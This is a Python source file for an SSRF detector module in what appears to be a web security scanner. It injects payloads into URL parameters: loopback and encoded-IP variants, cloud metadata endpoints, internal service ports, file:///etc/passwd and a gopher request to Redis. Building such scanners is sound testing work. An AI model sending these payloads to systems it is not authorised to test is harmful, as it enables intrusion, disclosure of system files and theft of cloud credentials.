# core/oob/ssrf.py

import socket
import ipaddress
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from core.models import Finding
from core.validator import validate_finding
from core.scoring import get_base_score, calculate_risk
from core.logger import log_info


class SSRFDetector:

    def __init__(self, request_engine, aggressive=False):
        self.request_engine = request_engine
        self.aggressive = aggressive  # NEW (safe default)
        self.internal_service_signals = []


    # ==========================================================
    # ORIGINAL INJECT (UNCHANGED)
    # ==========================================================

    def _inject(self, url, param, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if param not in params:
            return None

        params[param] = [payload]
        new_query = urlencode(params, doseq=True)

        return urlunparse(parsed._replace(query=new_query))


    # ==========================================================
    # ORIGINAL INTERNAL IP CHECK (UNCHANGED)
    # ==========================================================

    def _is_internal_ip(self, hostname):
        try:
            ip = socket.gethostbyname(hostname)
            ip_obj = ipaddress.ip_address(ip)

            return (
                ip_obj.is_private or
                ip_obj.is_loopback or
                ip_obj.is_reserved or
                ip_obj.is_link_local
            )
        except Exception:
            return False


    # ==========================================================
    # EXPANDED REBINDING PAYLOADS (UNCHANGED)
    # ==========================================================

    def _generate_rebinding_payloads(self):
        return [
            "http://127.0.0.1",
            "http://localhost",
            "http://0.0.0.0",
            "http://[::1]",
            "http://2130706433",
            "http://0x7f000001",
            "http://169.254.169.254",
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/user-data/",
            "http://metadata.google.internal",
            "http://100.100.100.200",
            "http://127.0.0.1.nip.io",
            "http://localhost.localdomain",
            "http://127.0.0.1:22",
            "http://127.0.0.1:3306",
            "http://127.0.0.1:6379",
            "http://127.0.0.1:8080",
        ]


    # ==========================================================
    # HARDENED RESPONSE DIFFERENCE CHECK (UNCHANGED)
    # ==========================================================

    def _significant_difference(self, baseline, response):
        try:
            base_body = baseline.get("body", "") if baseline else ""
            new_body = response.get("body", "") if response else ""

            base_status = baseline.get("status_code") if baseline else None
            new_status = response.get("status_code") if response else None

            base_len = len(base_body)
            new_len = len(new_body)

            length_diff = abs(base_len - new_len)

            if length_diff > 100 and length_diff > (base_len * 0.1):
                return True

            if base_status != new_status:
                return True

            return False

        except Exception:
            return False


    # ==========================================================
    # REDIRECT INTERNAL DETECTION (UNCHANGED)
    # ==========================================================

    def _redirect_points_internal(self, response):
        try:
            headers = response.get("headers", {})
            for key, value in headers.items():
                if str(key).lower() == "location":
                    host = urlparse(str(value)).hostname
                    if host and self._is_internal_ip(host):
                        return True
                    if host in ["169.254.169.254", "metadata.google.internal"]:
                        return True
            return False
        except Exception:
            return False


    # ==========================================================
    # NEW: Aggressive Internal Profiling Engine
    # ==========================================================

    def _profile_internal_service(self, baseline, response, elapsed):

        score = 0.0

        try:
            base_status = baseline.get("status_code")
            new_status = response.get("status_code")

            base_len = len(baseline.get("body", "")) if baseline else 0
            new_len = len(response.get("body", "")) if response else 0

            # Status change
            if base_status != new_status:
                score += 0.25

            # Length delta
            if abs(base_len - new_len) > max(150, base_len * 0.15):
                score += 0.25

            # Timeout signal
            if elapsed > 2.5:
                score += 0.30

            # Header variance
            base_headers = set(baseline.get("headers", {}).keys()) if baseline else set()
            new_headers = set(response.get("headers", {}).keys()) if response else set()

            if base_headers != new_headers:
                score += 0.20

            return min(score, 1.0)

        except Exception:
            return 0.0


    # ==========================================================
    # DETECT (WORKING LOGIC PRESERVED + OPTIONAL AGGRESSIVE)
    # ==========================================================

    def detect(self, url, candidate_params=None):

        findings = []
        self.internal_service_signals = []

        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        candidate_params = set(candidate_params or [])

        if not params:
            return findings

        max_requests = 40
        request_count = 0

        def safe_get(u):
            nonlocal request_count
            if request_count >= max_requests:
                return None
            request_count += 1
            return self.request_engine.get(u)

        try:
            baseline = safe_get(url)
        except Exception:
            baseline = {}

        if baseline is None:
            return findings

        rebinding_payloads = self._generate_rebinding_payloads()

        try:
            from core.adaptive_profile import AdaptiveScanProfile
            adaptive = AdaptiveScanProfile(self.request_engine, url)
            rebinding_payloads = rebinding_payloads[:adaptive.max_ssrf_payloads()]
        except Exception:
            pass

        protocol_payloads = [
            "file:///etc/passwd",
            "file:///c:/windows/win.ini",
            "gopher://127.0.0.1:6379/_INFO",
        ]

        for param in params:

            if candidate_params and param not in candidate_params:
                continue

            original_value = params[param][0]

            if original_value.isdigit():
                continue

            # ==================================================
            # REBINDING LOOP
            # ==================================================

            for payload in rebinding_payloads:

                injected = self._inject(url, param, payload)
                if not injected:
                    continue

                start = time.time()
                response = safe_get(injected)
                elapsed = time.time() - start

                if response is None:
                    return findings

                body = response.get("body", "")
                status = response.get("status_code")
                hostname = urlparse(payload).hostname

                internal_redirect_hint = False

                # Redirect internal hint
                if status in [301, 302, 307, 308]:
                    if self._redirect_points_internal(response):
                        internal_redirect_hint = True
                        log_info(f"[SSRF] Internal redirect hint observed: param={param}")

                # DNS rebinding detection
                if hostname and self._is_internal_ip(hostname):
                    if (
                        status in [200, 301, 302, 401, 403]
                        and not internal_redirect_hint
                        and self._significant_difference(baseline, response)
                    ):
                        base = get_base_score("high")
                        conf = 0.85
                        risk = calculate_risk(base, conf)

                        findings.append(validate_finding(Finding(
                            vuln_type="ssrf_dns_rebinding",
                            severity="high",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk,
                            payload=payload,
                            evidence=f"status={status} internal fetch behavior changed"
                        )))
                        break

                # ==============================
                # AGGRESSIVE MODE (OPTIONAL)
                # ==============================

                if self.aggressive:
                    profile_score = self._profile_internal_service(
                        baseline,
                        response,
                        elapsed
                    )

                    if profile_score >= 0.6:
                        evidence = f"profile_score={profile_score:.2f} elapsed={elapsed:.2f}s"
                        log_info(f"[SSRF] Internal service signal observed: param={param} {evidence}")

                        self.internal_service_signals.append({
                            "parameter": param,
                            "url": injected,
                            "payload": payload,
                            "evidence": evidence
                        })

            # ==================================================
            # PROTOCOL CONFUSION (UNCHANGED)
            # ==================================================

            for payload in protocol_payloads:

                injected = self._inject(url, param, payload)
                if not injected:
                    continue

                response = safe_get(injected)
                if response is None:
                    return findings

                body = response.get("body", "").lower()

                if "root:x:" in body or "[extensions]" in body:
                    indicator = "root:x:" if "root:x:" in body else "[extensions]"
                    base = get_base_score("critical")
                    conf = 0.95
                    risk = calculate_risk(base, conf)

                    findings.append(validate_finding(Finding(
                        vuln_type="ssrf_protocol_confusion",
                        severity="critical",
                        parameter=param,
                        url=injected,
                        confidence=conf,
                        risk_score=risk,
                        payload=payload,
                        evidence=f"file disclosure indicator: {indicator}"
                    )))
                    break

        return findings


if __name__ == "__main__":
    print("HARDENED SSRF DETECTOR ACTIVE")
